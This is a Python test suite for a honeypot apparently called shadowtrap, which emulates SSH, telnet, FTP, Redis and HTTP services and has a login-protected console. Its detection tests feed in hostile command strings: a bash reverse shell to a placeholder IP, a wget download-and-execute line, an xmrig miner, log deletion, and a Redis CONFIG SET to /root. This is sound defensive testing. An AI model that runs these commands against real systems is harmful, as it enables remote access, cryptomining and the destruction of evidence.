"""End-to-end tests: real clients against real listeners on localhost.

Run: python -m unittest discover -s tests -t .
"""
import asyncio
import json
import os
import shutil
import socket
import tempfile
import unittest
import urllib.error
import urllib.request
from pathlib import Path

import asyncssh

from shadowtrap.__main__ import start, stop
from shadowtrap.config import Settings
from shadowtrap.detection import analyze_command
from shadowtrap.fetch import resolve_public


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def http(url, data=None, headers=None):
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with urllib.request.urlopen(request, timeout=10) as r:
            return r.status, {k.lower(): v for k, v in r.headers.items()}, r.read()
    except urllib.error.HTTPError as e:
        return e.code, {k.lower(): v for k, v in e.headers.items()}, e.read()


class Detection(unittest.TestCase):
    def rules(self, command):
        return {h["rule"] for h in analyze_command(command)}

    def test_no_substring_false_positives(self):
        for command in ("sync", "echo show", "funny"):
            self.assertEqual(self.rules(command), set(), command)

    def test_real_attacks_are_flagged(self):
        self.assertIn("log-clear", self.rules("rm -rf /var/log"))
        self.assertIn("cron", self.rules("crontab -e"))
        self.assertIn("miner", self.rules("./xmrig -o stratum+tcp://x:3333"))
        self.assertIn("download-exec", self.rules("cd /tmp; wget http://x/a.sh; chmod +x a.sh"))
        self.assertIn("reverse-shell", self.rules("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"))

    def test_fetch_refuses_internal_addresses(self):
        for host in ("127.0.0.1", "169.254.169.254", "10.0.0.1", "::1"):
            with self.assertRaises(ValueError):
                resolve_public(host, 80)


class EndToEnd(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        self.dir = Path(tempfile.mkdtemp())
        self.settings = Settings(
            data_dir=self.dir, bind="127.0.0.1", geoip_provider="none", accept_after=2,
            admin_password="unit-test-password", viewer_password="viewer-test-password",
            ssh_port=free_port(), telnet_port=free_port(), http_port=free_port(), ftp_port=free_port(),
            redis_port=free_port(), dashboard_port=free_port())
        self.core, self.servers, self.tasks = await start(self.settings)
        self.console = f"http://127.0.0.1:{self.settings.dashboard_port}"
        self.decoy = f"http://127.0.0.1:{self.settings.http_port}"

    async def asyncTearDown(self):
        await stop(self.core, self.servers, self.tasks)
        shutil.rmtree(self.dir, ignore_errors=True)

    async def settle(self):
        await asyncio.sleep(0.5)
        await self.core.queue.join()

    def ssh(self, password):
        return asyncssh.connect("127.0.0.1", self.settings.ssh_port, username="root", password=password,
                                known_hosts=None, client_keys=None, agent_path=None)

    async def test_ssh_exec_shell_and_sftp(self):
        with self.assertRaises(asyncssh.PermissionDenied):
            await self.ssh("first")
        async with self.ssh("second") as conn:
            result = await conn.run("whoami; cd /tmp && pwd")
            self.assertEqual(result.stdout, "root\n/tmp\n")
            result = await conn.run("echo '#!/bin/sh evil payload here' > /tmp/x.sh; cat /tmp/x.sh")
            self.assertIn("evil payload", result.stdout)
            async with conn.create_process(term_type="xterm") as process:
                process.stdin.write("cat /etc/passwd\nexit\n")
                self.assertIn("root:x:0:0", await asyncio.wait_for(process.stdout.read(), 10))
            async with conn.start_sftp_client() as sftp:
                async with sftp.open("dropper.bin", "wb") as handle:
                    await handle.write(b"\x7fELF uploaded sample")
                with self.assertRaises(asyncssh.SFTPError):
                    await sftp.symlink("/etc/passwd", "leak")
            result = await conn.run("echo -e '\\xZZ'; echo still-alive")
            self.assertIn("still-alive", result.stdout)
            with self.assertRaises(asyncssh.Error):
                await conn.open_connection("example.com", 80)
        await self.settle()
        db = self.core.db
        self.assertEqual(db.scalar("SELECT COUNT(*) FROM credentials"), 2)
        self.assertGreaterEqual(db.scalar("SELECT SUM(commands) FROM sessions"), 3)
        self.assertEqual({r["source"] for r in db.rows("SELECT source FROM artifacts")}, {"shell-write", "sftp/scp"})
        self.assertTrue(db.scalar("SELECT COUNT(*) FROM alerts WHERE rule='proxy-abuse'"))
        self.assertEqual(os.listdir(self.dir / "tmp"), [])
        # retention removes the captured files as well as the rows
        db.execute("UPDATE artifacts SET last_seen=0")
        self.core.purge()
        self.assertEqual(os.listdir(self.dir / "artifacts"), [])

    async def test_telnet_ftp_redis_http(self):
        reader, writer = await asyncio.open_connection("127.0.0.1", self.settings.telnet_port)
        for expect, reply in ((b"login: ", b"root\r\n"), (b"Password: ", b"a\r\n"), (b"login: ", b"root\r\n"),
                              (b"Password: ", b"b\r\n"), (b"# ", b"uname -a\r\n")):
            await asyncio.wait_for(reader.readuntil(expect), 10)
            writer.write(reply)
        self.assertIn(b"GNU/Linux", await asyncio.wait_for(reader.readuntil(b"# "), 10))
        writer.close()

        reader, writer = await asyncio.open_connection("127.0.0.1", self.settings.ftp_port)
        writer.write(b"USER anonymous\r\nPASS guess\r\nQUIT\r\n")
        self.assertIn(b"530", await asyncio.wait_for(reader.read(), 10))
        writer.close()

        reader, writer = await asyncio.open_connection("127.0.0.1", self.settings.redis_port)
        writer.write(b"*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n$5\r\n/root\r\nQUIT\r\n")
        self.assertIn(b"+OK", await asyncio.wait_for(reader.read(), 10))
        writer.close()

        _, headers, body = await asyncio.to_thread(http, self.decoy + "/.env")
        self.assertIn("nginx", headers.get("server", ""))
        secret = dict(line.split("=", 1) for line in body.decode().split())["DB_PASSWORD"]
        await asyncio.to_thread(http, self.decoy + "/login", f"username=admin&password={secret}".encode())
        status, _, _ = await asyncio.to_thread(http, self.decoy + "/api/events")
        self.assertEqual(status, 404)  # the decoy never exposes the console
        await self.settle()
        rules = {r["rule"] for r in self.core.db.rows("SELECT rule FROM alerts")}
        self.assertTrue({"redis-abuse", "secrets", "canary", "intrusion"} <= rules, rules)

    async def test_console_security_and_api(self):
        def get(path, **kw):
            return asyncio.to_thread(http, self.console + path, **kw)

        for path in ("/api/overview", "/api/events", "/api/alerts", "/api/system", "/api/export/json", "/api/me"):
            self.assertEqual((await get(path))[0], 401, path)

        async def login(user, password):
            body = json.dumps({"username": user, "password": password}).encode()
            status, headers, _ = await get("/api/login", data=body, headers={"Content-Type": "application/json"})
            return status, headers.get("set-cookie", "")

        status, cookie = await login("viewer", "viewer-test-password")
        viewer = {"Cookie": cookie.split(";")[0]}
        self.assertEqual(status, 200)
        self.assertIn("samesite=strict", cookie.lower())
        self.assertEqual((await get("/api/audit", headers=viewer))[0], 403)

        _, cookie = await login("admin", "unit-test-password")
        admin = {"Cookie": cookie.split(";")[0]}
        for path in ("/", "/static/app.js", "/api/overview", "/api/overview?hours=0", "/api/events?q=x",
                     "/api/alerts?status=open", "/api/sessions", "/api/attackers", "/api/campaigns", "/api/mitre",
                     "/api/artifacts", "/api/iocs", "/api/system", "/api/audit", "/api/export/blocklist",
                     "/api/export/csv", "/api/export/json", "/api/export/stix"):
            self.assertEqual((await get(path, headers=admin))[0], 200, path)
        status, _, _ = await get("/api/logout", data=b"{}", headers={**admin, "Origin": "http://evil.example"})
        self.assertEqual(status, 403)
        self.assertEqual((await get("/docs"))[0], 404)

        for _ in range(5):
            await login("admin", "wrong")
        self.assertEqual((await login("admin", "unit-test-password"))[0], 429)


if __name__ == "__main__":
    unittest.main()
